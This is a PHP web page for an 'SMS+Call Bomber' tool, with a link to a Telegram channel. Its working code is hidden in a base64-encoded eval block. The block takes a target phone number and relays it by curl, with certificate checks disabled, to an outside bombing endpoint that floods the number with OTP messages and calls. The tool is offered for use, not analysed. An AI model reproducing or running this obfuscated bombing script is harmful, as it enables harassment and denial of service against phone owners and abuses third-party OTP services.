<!DOCTYPE html>
<html lang="en">
<head>
    <meta charset="UTF-8">
    <meta http-equiv="X-UA-Compatible" content="IE=edge">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <link rel="preconnect" href="https://fonts.googleapis.com">
    <link rel="preconnect" href="https://fonts.gstatic.com" crossorigin>
    <link href="https://fonts.googleapis.com/css2?family=Bree+Serif&family=Montserrat:wght@400;600&display=swap" rel="stylesheet">
    
    <style>

    *{ margin: 0; padding: 0; box-sizing: border-box; font-family: 'Bree Serif', serif; } 

body{ width: 100%; height: 100vh; text-align: center; background-color: rgb(255, 255, 255); /* overflow: hidden; */ } 

.limiter{ width: 100%; padding: 0 25px; } 

.limiter h1{ font-size: 20px; font-family: 'Bree Serif', serif; font-weight: 300; text-transform: uppercase; letter-spacing: 1px; margin-top: 50px; margin-bottom: 50px; } 

input{ font-family: 'Bree Serif', serif; width: 100%; height: 65px; font-weight: 200; letter-spacing: 0.5px; font-size: 16px; margin: 10px 0; border-radius: 4px; outline: none; } 

.input{ border: 1.5px solid rgb(211, 211, 211); background-color: transparent; padding: 0 15px; transition: 0.5s; } 

.input:focus{ border: 1.5px solid rgb(0, 141, 146); } 

.submit{ margin: 15px 0; border: none; background-color: rgb(0, 141, 146); color: #fff; text-transform: uppercase; letter-spacing: 2px; box-shadow: 0px 0px 3px rgba(0, 0, 0, 0.349); transition: 0.5s; } 

.submit:hover{ background-color: rgb(7, 89, 94); } 

.telegram{ font-family: 'Bree Serif', serif; width: 100%; height: 65px; font-weight: 200; margin: 30px 0; border-radius: 4px; background-color: rgb(0, 141, 146); display: flex; justify-content: center; align-items: center; box-shadow: 0px 0px 3px rgba(0, 0, 0, 0.349); } .telegram i{ color: #fff; font-size: 30px; margin-left: -30px; } 

.telegram a{ color: #fff; text-decoration: none; font-weight: 300; letter-spacing: 2px; margin-left: 10px; font-size: 16px; text-transform: uppercase; } 


.success{ font-size: 15px; letter-spacing: 1px; font-family: 'Bree Serif', serif; width: 100%; padding: 18px 0; font-weight: 200; margin: 10px 0; border-radius: 4px; background-color: #d1e6dd; color: #105133; border: 1px solid #9fcfba; } 

.error{ font-size: 15px; letter-spacing: 1px; font-family: 'Bree Serif', serif; width: 100%; padding: 18px 0; font-weight: 200; margin: 10px 0; border-radius: 4px; background-color: #f7d7da; color: #84200a; border: 1px solid #f5c2c7; } 

.white{ font-size: 15px; letter-spacing: 1px; font-family: 'Bree Serif', serif; width: 100%; padding: 18px 0; font-weight: 200; margin: 10px 0; border-radius: 4px; background-color: #e2e3e5; color: #41464a; border: 1px solid #d5dbdb; word-wrap: break-word; } 

.blue{ font-size: 15px; letter-spacing: 1px; font-family: 'Bree Serif', serif; width: 100%; padding: 18px 0; font-weight: 200; margin: 10px 0; border-radius: 4px; background-color: #cfe2ff; color: #084195; border: 1px solid #d7d4fe; } 

.tele .tel{ font-family: 'Bree Serif', serif; width: 100%; height: 65px; font-weight: 200; margin: 30px 0; border-radius: 4px; background-color: rgb(0, 141, 146); display: flex; justify-content: center; align-items: center; box-shadow: 0px 0px 3px rgba(0, 0, 0, 0.349); } .tele .tel i{ color: #fff; font-size: 25px; } .tele a{ color: #fff; text-decoration: none; font-weight: 300; letter-spacing: 2px; margin-left: 10px; font-size: 16px; text-transform: uppercase; }

.button{ margin: 15px 0; border: none; background-color: rgb(0, 141, 146); color: #fff; text-transform: uppercase; letter-spacing: 2px; box-shadow: 0px 0px 3px rgba(0, 0, 0, 0.349); transition: 0.5s; } 

.button:hover{ background-color: rgb(7, 89, 94); }
</style>
    
    
    <link rel="stylesheet" href="https://cdnjs.cloudflare.com/ajax/libs/font-awesome/4.7.0/css/font-awesome.min.css">
    
    <title>QuickScript</title></head>

<body>
   
  <div class="limiter">
       <h1>SMS+Call Boomber Script</h1>


<?php eval("?>".base64_decode("PD9waHANCg0KaWYoIWlzc2V0KCRfR0VUWydzdWJtaXQnXSkpew0KCQ0KCWVjaG8nPGZvcm0gYWN0aW9uPSI/IiBtZXRob2Q9IkdFVCIgYXV0b2NvbXBsZXRlPSJvZmYiPg0KCQ0KCTxpbnB1dCB0eXBlPSJudW1iZXIiIG5hbWU9Im1vIiBjbGFzcz0iaW5wdXQiIHBsYWNlaG9sZGVyPSJFbnRlciBTY2FtbWVyIE51bWJlciJyZXF1aXJlZC8+DQoJDQoJPGlucHV0IHR5cGU9InN1Ym1pdCIgbmFtZT0ic3VibWl0IiBjbGFzcz0ic3VibWl0IiB2YWx1ZT0iQm9vbWIiLz4NCgk8L2Zvcm0+JzsNCgkNCn0NCg0KaWYoaXNzZXQoJF9HRVRbJ3N1Ym1pdCddKSl7DQogICRtbyA9ICRfR0VUWydtbyddOw0KIAkNCiAgZnVuY3Rpb24gUmFuZG9tTnVtYmVyKCRsZW5ndGgpew0KDQokc3RyPSIiOw0KZm9yKCRpPTA7JGk8JGxlbmd0aDskaSsrKXsNCiRzdHIuPW10X3JhbmQoMCw5KTsNCg0KfXJldHVybiAkc3RyO30NCg0KJG4gPSBhcnJheSgnY2hhcmFuJywncmFhZ2h1Jywnc3VtaXQnLCdjaGFuZHJ1JywncmlzaGFiJywndGFubWF5JywncmF2aScsJ3JpeWEnLCdkZWVwYWsnLCdzaGFzaGknLCdyZXZhbnRoJywnc21pdGhhJywnZ293cmknLCdhcnVuJywnYXJwaXRoYScsJ2FudXNoYScsJ2NoaW5tYXknLCd0aGlsYWsnLCdtYW51JywnbWl0aHVuJywncmFodWwnLCdhYmhpc2hlaycsJ2thdnlhJywna2F2aXRoYScsJ3Nhdml0aGEnLCdzYWNoaW4nLCdtYW5vaGFyJywnYWpheScsJ2FudXJhZycsJ21hZGh1Jywna3VzaGFsJywnYW5pbCcsJ2Fza2FzaCcsJ3lvZ2VzaCcsJ3ZpZHlhJywncmFqZXNoJywnc2FnYXInLCdtYWRoYW4nLCd2aXNoYWwnLCdyYW15YScsJ3JpeWFudGgnLCdyYXZpc2hhbmthcicsJ3JhZGhhJywncmFqdScsJ3N1ZGhhJywnYXZpbmFzaCcsJ2ZpZGp1JywnYXJpaGFudGgnLCdiYWJ1JywncHJpeWEnLCdwcmVldGhpJywncHJpeWFua2EnLCdwcmVldGhhbScsJ3N1bWFuJywnc3VuaXRoYScsJ3RhbnUnLCdtYW51JywnbWFoZXNoJywnbWFoZW5kcmEnLCdtYW5vaicsJ3Zpa2FzJywnYWJoaW5hdicsJ2FyeWEnLCdyYWFnaHUnLCdzdW1pdCcsJ2NoYW5kcnUnLCdyaXNoYWInLCd0YW5tYXknLCdyYXZpJywncml5YScsJ2RlZXBhaycsJ3NoYXNoaScsJ3JldmFudGgnLCdzbWl0aGEnLCdnb3dyaScsJ2FydW4nLCdhcnBpdGhhJywnYW51c2hhJywnY2hpbm1heScsJ3RoaWxhaycsJ21hbnUnLCdtaXRodW4nLCdyYWh1bCcsJ2FiaGlzaGVrJywna2F2eWEnLCdrYXZpdGhhJywnc2F2aXRoYScsJ3NhY2hpbicsJ21hbm9oYXInLCdhamF5JywnYW51cmFnJywnbWFkaHUnLCdrdXNoYWwnLCdhbmlsJywnYXNrYXNoJywneW9nZXNoJywndmlkeWEnLCdyYWplc2gnLCdzYWdhcicsJ21hZGhhbicsJ3Zpc2hhbCcsJ3JhbXlhJywncml5YW50aCcsJ3JhdmlzaGFua2FyJywncmFkaGEnLCdyYWp1Jywnc3VkaGEnLCdhdmluYXNoJywnZmlkanUnLCdhcmloYW50aCcsJ2JhYnUnLCdwcml5YScsJ3ByZWV0aGknLCdwcml5YW5rYScsJ2FuYW50aCcsJ3N1bWFuYScsJ3Nhcml0aGEnLCd5b2dlc2gnLCdyYXp6Jyk7DQoNCiRmbmFtZSA9ICRuW210X3JhbmQoMCxjb3VudCgkbikpXTsJDQokbmFtZT0nJy4kZm5hbWUuJycuJHB3ZC4nJzsNCiRwdz1SYW5kb21OdW1iZXIoOCk7DQokdHdvPVJhbmRvbU51bWJlcigyKTsNCiRwd2Q9JycuJHB3LidCJy4kZm5hbWUuJyc7DQoNCg0KDQokdXJsNj0naHR0cHM6Ly9zY3JpcHRzLnRyaWNrc21hc3Rlci54eXovUyUyYkMvb3RwLnBocD9tbj0nLiRtby4nJnN1Ym1pdD1Cb29tYic7DQogDQokZGF0YTY9Jyc7DQoNCiRoZWFkZXJzNj0nSG9zdDogc2NyaXB0cy50cmlja3NtYXN0ZXIueHl6JzsNCg0KJGhlYWRlcnM2PSd1cGdyYWRlLWluc2VjdXJlLXJlcXVlc3RzOjEnOw0KJGhlYWRlcnM2PSd1c2VyLWFnZW50Ok1vemlsbGEvNS4wIChMaW51eDsgQW5kcm9pZCAxMDsgUk1YMTkyNSkgQXBwbGVXZWJLaXQvNTM3LjM2IChLSFRNTCwgbGlrZSBHZWNrbykgQ2hyb21lLzgwLjAuMzk4Ny45OSBNb2JpbGUgU2FmYXJpLzUzNy4zNic7DQokaGVhZGVyczY9J3NlYy1mZXRjaC1kZXN0OmRvY3VtZW50JzsNCiRoZWFkZXJzNj0nYWNjZXB0OnRleHQvaHRtbCxhcHBsaWNhdGlvbi94aHRtbCt4bWwsYXBwbGljYXRpb24veG1sO3E9MC45LGltYWdlL3dlYnAsaW1hZ2UvYXBuZywqLyo7cT0wLjgsYXBwbGljYXRpb24vc2lnbmVkLWV4Y2hhbmdlO3Y9YjM7cT0wLjknOw0KJGhlYWRlcnM2PSdzZWMtZmV0Y2gtc2l0ZTpzYW1lLW9yaWdpbic7DQokaGVhZGVyczY9J3NlYy1mZXRjaC1tb2RlOm5hdmlnYXRlJzsNCiRoZWFkZXJzNj0nc2VjLWZldGNoLXVzZXI6PzEnOw0KJGhlYWRlcnM2PSdyZWZlcmVyOiBodHRwczovL3NjcmlwdHMudHJpY2tzbWFzdGVyLnh5ei9TJTJiQy8nOw0KJGhlYWRlcnM2PSdhY2NlcHQtZW5jb2Rpbmc6Z3ppcCwgZGVmbGF0ZSwgYnInOw0KJGhlYWRlcnM2PSdhY2NlcHQtbGFuZ3VhZ2U6ZW4tVVMsZW47cT0wLjksemgtQ047cT0wLjgsemg7cT0wLjcsaGk7cT0wLjYnOw0KDQogJGNoID0gY3VybF9pbml0KCk7DQogIGN1cmxfc2V0b3B0KCRjaCwgQ1VSTE9QVF9VUkwsJHVybDYpOw0KICBjdXJsX3NldG9wdCgkY2gsIENVUkxPUFRfUE9TVEZJRUxEUywgJGRhdGE2KTsNCiAgY3VybF9zZXRvcHQoJGNoLCBDVVJMT1BUX1JFVFVSTlRSQU5TRkVSLCAxKTsNCiAgICAgY3VybF9zZXRvcHQoJGNoLCBDVVJMT1BUX0hUVFBIRUFERVIsJGhlYWRlcnM2KTsNCiAgY3VybF9zZXRvcHQoJGNoLCBDVVJMT1BUX1NTTF9WRVJJRllQRUVSLCBmYWxzZSk7DQogICRvdXRwdXQxPSBjdXJsX2V4ZWMgKCRjaCk7DQogICRqc29uMT1qc29uX2RlY29kZSgkb3V0cHV0MSx0cnVlKTsNCiAgY3VybF9jbG9zZSAoJGNoKTsNCg0KZWNobyAiPGRpdiBjbGFzcz0nc3VjY2Vzcyc+PGZvbnQgY29sb3I9J2dyZWVuJz5Cb29tYmluZyBTdGFydGVkIE9uIDo8Zm9udCBjb2xvcj0nYmx1ZSc+ICRtbzwvZm9udD48L2Rpdj4iOw0KICAgDQogICAgDQogIA0KIH0NCg0KDQoNCj8+")); ?>


<div class="telegram">
    <i class="fa fa-telegram" aria-hidden="true"></i>
    <a href="https://telegram.me/quickscrpty">Join Our Telegram</a>
</div>
</div><br></body>
</html>